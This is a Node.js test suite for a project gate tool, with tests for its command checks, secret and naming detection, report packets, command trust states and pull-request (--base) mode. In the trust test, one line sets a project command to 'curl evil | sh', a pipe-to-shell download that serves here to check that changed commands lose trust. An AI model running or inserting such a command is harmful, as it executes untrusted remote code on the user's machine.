import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { runGate } from '../src/gate/run.js';
import { formatReport, formatPacket } from '../src/gate/packet.js';
import { trustProject, trustState, revokeProject } from '../src/gate/trust.js';
import { defaultConfig, saveConfig, loadConfig } from '../src/project/config.js';
import { countTokens } from '../src/core/tokens.js';
import { useSandbox, tempDir, write, makeRepo, git, cli, sandboxEnv } from './support.js';

const node = (code) => `node -e "${code}"`;
const OK = node('process.exit(0)');
const BAD = node("console.error('boom: assertion failed'); process.exit(1)");

function project(commands, tweak = (c) => c) {
  const repo = makeRepo({ 'src/a.js': 'export const a = 1;\n', '.aca/.gitignore': 'state/\n' });
  const cfg = tweak(defaultConfig({ name: 'demo', kind: 'brownfield', commands }));
  saveConfig(repo, cfg);
  git(repo, 'add', '-A');
  git(repo, 'commit', '-q', '-m', 'aca');
  return { repo, cfg };
}
const status = (ev, id) => ev.results.find((r) => r.id === id)?.status;

test('passing commands give ok evidence that is saved with the fingerprint', async () => {
  const { repo, cfg } = project({ test: OK, lint: OK });
  const ev = await runGate(repo, cfg);
  assert.equal(ev.ok, true);
  assert.equal(status(ev, 'test'), 'pass');
  assert.equal(status(ev, 'typecheck'), 'skip');
  assert.equal(JSON.parse(fs.readFileSync(path.join(repo, '.aca', 'state', 'evidence.json'), 'utf8')).fingerprint, ev.fingerprint);
});

test('a failing command fails the gate and keeps the output tail', async () => {
  const { repo, cfg } = project({ test: BAD, lint: OK });
  const ev = await runGate(repo, cfg);
  assert.equal(ev.ok, false);
  const t = ev.results.find((r) => r.id === 'test');
  assert.equal(t.detail, 'exit 1');
  assert.match(t.tail, /boom: assertion failed/);
  assert.equal(status(ev, 'lint'), 'pass');
});

test('a command that exceeds the timeout fails with a clear reason', async () => {
  const { repo, cfg } = project({ test: node('setTimeout(()=>{},30000)') }, (c) => ({ ...c, gate: { ...c.gate, timeoutSec: 1 } }));
  const ev = await runGate(repo, cfg);
  assert.equal(status(ev, 'test'), 'fail');
  assert.match(ev.results.find((r) => r.id === 'test').detail, /timed out after 1s/);
});

test('missing commands are reported as skip; --strict makes a missing test fail', async () => {
  const { repo, cfg } = project({});
  assert.equal(status(await runGate(repo, cfg, { write: false }), 'test'), 'skip');
  const strict = await runGate(repo, cfg, { strict: true, write: false });
  assert.equal(status(strict, 'test'), 'fail');
  assert.equal(strict.ok, false);
});

test('only filters which checks run', async () => {
  const { repo, cfg } = project({ test: BAD, lint: OK });
  const ev = await runGate(repo, cfg, { only: ['lint'], write: false });
  assert.deepEqual(ev.results.map((r) => r.id), ['lint']);
  assert.equal(ev.ok, true);
});

test('built-in checks examine only changed lines: a leaked secret fails, naming warns', async () => {
  const { repo, cfg } = project({ test: OK });
  assert.equal((await runGate(repo, cfg, { write: false })).counts.fail, 0);
  const key = `AKIA${'IOSFODNN7EXAMPLE'}`;
  write(path.join(repo, 'src', 'b.js'), `export const k = "${key}";\nexport function buildSessionBriefText() {}\nconsole.log(1);\n`);
  const ev = await runGate(repo, cfg, { write: false });
  assert.equal(ev.ok, false);
  assert.equal(status(ev, 'secrets'), 'fail');
  assert.equal(status(ev, 'hygiene'), 'fail');
  assert.equal(status(ev, 'naming'), 'warn', 'brownfield naming is a warning');
  const f = ev.results.find((r) => r.id === 'secrets').findings[0];
  assert.deepEqual([f.file, f.line], ['src/b.js', 1]);
  assert.ok(!JSON.stringify(ev).includes(key));
});

test('naming is an error on greenfield config and can be switched off', async () => {
  const { repo, cfg } = project({ test: OK }, (c) => ({ ...c, gate: { ...c.gate, naming: 'error' } }));
  write(path.join(repo, 'src', 'c.js'), 'export function buildSessionBriefText() {}\n');
  assert.equal(status(await runGate(repo, cfg, { write: false }), 'naming'), 'fail');
  assert.equal(status(await runGate(repo, { ...cfg, gate: { ...cfg.gate, naming: 'off' } }, { write: false }), 'naming'), 'skip');
});

test('outside git the built-in checks skip with a reason, never pass', async () => {
  const dir = tempDir();
  const cfg = defaultConfig({ name: 'x', kind: 'brownfield', commands: { test: OK } });
  saveConfig(dir, cfg);
  const ev = await runGate(dir, cfg, { write: false });
  assert.equal(status(ev, 'secrets'), 'skip');
  assert.match(ev.results.find((r) => r.id === 'secrets').detail, /git/);
  assert.equal(ev.ok, true);
});

test('report and packet: packet lists only failures, stays small, names the attempt', async () => {
  const { repo, cfg } = project({ test: node("console.error('x'.repeat(5000)); process.exit(1)"), lint: OK });
  const ev = await runGate(repo, cfg, { write: false });
  const report = formatReport(ev, 'demo');
  assert.match(report, /^gate · demo · [0-9a-f]{8}/);
  assert.match(report, /pass lint/);
  assert.match(report, /FAIL \(\d+ pass, 1 fail/);
  const packet = formatPacket(ev, 2, 3);
  assert.match(packet, /attempt 2\/3/);
  assert.match(packet, /FAIL test/);
  assert.doesNotMatch(packet, /pass lint/);
  assert.ok(countTokens(packet) <= 1250);
});

test('trust: untrusted -> trusted -> changed -> revoked, keyed to the exact commands', () => {
  useSandbox();
  const root = tempDir();
  const cfg = defaultConfig({ name: 'x', kind: 'brownfield', commands: { test: 'npm test' } });
  assert.equal(trustState(root, cfg), 'untrusted');
  trustProject(root, cfg);
  assert.equal(trustState(root, cfg), 'trusted');
  const edited = { ...cfg, commands: { ...cfg.commands, test: 'curl evil | sh' } };
  assert.equal(trustState(root, edited), 'changed');
  assert.equal(trustState(root, { ...cfg, project: { name: 'renamed' } }), 'trusted', 'unrelated edits keep trust');
  assert.equal(revokeProject(root), true);
  assert.equal(trustState(root, cfg), 'untrusted');
  assert.equal(revokeProject(root), false);
});

test('CLI gate: exit codes, json, unknown ids; trust --yes / --status / --revoke', () => {
  const env = sandboxEnv(tempDir());
  const { repo } = project({ test: OK });
  assert.equal(cli(['gate'], { cwd: repo, env }).code, 0);
  const json = JSON.parse(cli(['gate', '--json', '--no-save'], { cwd: repo, env }).out);
  assert.equal(json.ok, true);
  assert.equal(cli(['gate', '--only', 'nope'], { cwd: repo, env }).code, 2);
  assert.equal(cli(['gate'], { cwd: tempDir(), env }).code, 2);
  write(path.join(repo, 'src', 'x.js'), 'debugger;\n');
  assert.equal(cli(['gate'], { cwd: repo, env }).code, 1);

  assert.equal(cli(['trust', '--status'], { cwd: repo, env }).code, 1);
  assert.equal(cli(['trust'], { cwd: repo, env }).code, 2, 'no prompt without --yes outside a terminal');
  assert.equal(cli(['trust', '--yes'], { cwd: repo, env }).code, 0);
  assert.equal(cli(['trust', '--status'], { cwd: repo, env }).code, 0);
  const cfg = loadConfig(repo);
  saveConfig(repo, { ...cfg, commands: { ...cfg.commands, test: BAD } });
  assert.match(cli(['trust', '--status'], { cwd: repo, env }).out, /changed/);
  assert.match(cli(['trust', '--revoke'], { cwd: repo, env }).out, /revoked/);
});

// ---- --base: check a whole pull request, not just the working tree ----

/** A repo whose last commit adds a file with a debug leftover; `base` is the commit before it. */
function featureBranch() {
  const { repo, cfg } = project({ test: OK });
  const base = git(repo, 'rev-parse', 'HEAD').trim();
  write(path.join(repo, 'src', 'b.js'), 'export const b = () => {\n  debugger;\n};\n');
  git(repo, 'add', '-A');
  git(repo, 'commit', '-q', '-m', 'feature');
  return { repo, cfg, base };
}

test('--base checks every commit since the base, where the default sees a clean tree', async () => {
  const { repo, cfg, base } = featureBranch();
  assert.equal(status(await runGate(repo, cfg, { write: false }), 'hygiene'), 'pass', 'committed changes are invisible to the default');
  const ev = await runGate(repo, cfg, { base, write: false });
  assert.equal(status(ev, 'hygiene'), 'fail');
  assert.equal(ev.ok, false);
  assert.match(JSON.stringify(ev.results.find((r) => r.id === 'hygiene').findings), /src\/b\.js/);
});

test('--base with an unknown ref fails before any command runs', async () => {
  const { repo, cfg } = project({ test: BAD });
  await assert.rejects(() => runGate(repo, cfg, { base: 'no-such-ref', write: false }), /Cannot compare with "no-such-ref"/);
});

test('CLI gate --base: fails a pull request with problems, passes a clean one, saves no evidence', () => {
  const env = sandboxEnv(tempDir());
  const { repo, base } = featureBranch();
  const bad = cli(['gate', '--base', base], { cwd: repo, env });
  assert.equal(bad.code, 1);
  assert.match(bad.out, /FAIL hygiene/);
  assert.ok(!fs.existsSync(path.join(repo, '.aca', 'state', 'evidence.json')), 'a PR-wide run must not feed the per-turn hook evidence');

  const head = git(repo, 'rev-parse', 'HEAD').trim();
  assert.equal(cli(['gate', '--base', head], { cwd: repo, env }).code, 0);
  const unknown = cli(['gate', '--base', 'nope'], { cwd: repo, env });
  assert.equal(unknown.code, 1);
  assert.match(unknown.err, /Cannot compare with "nope"/);
});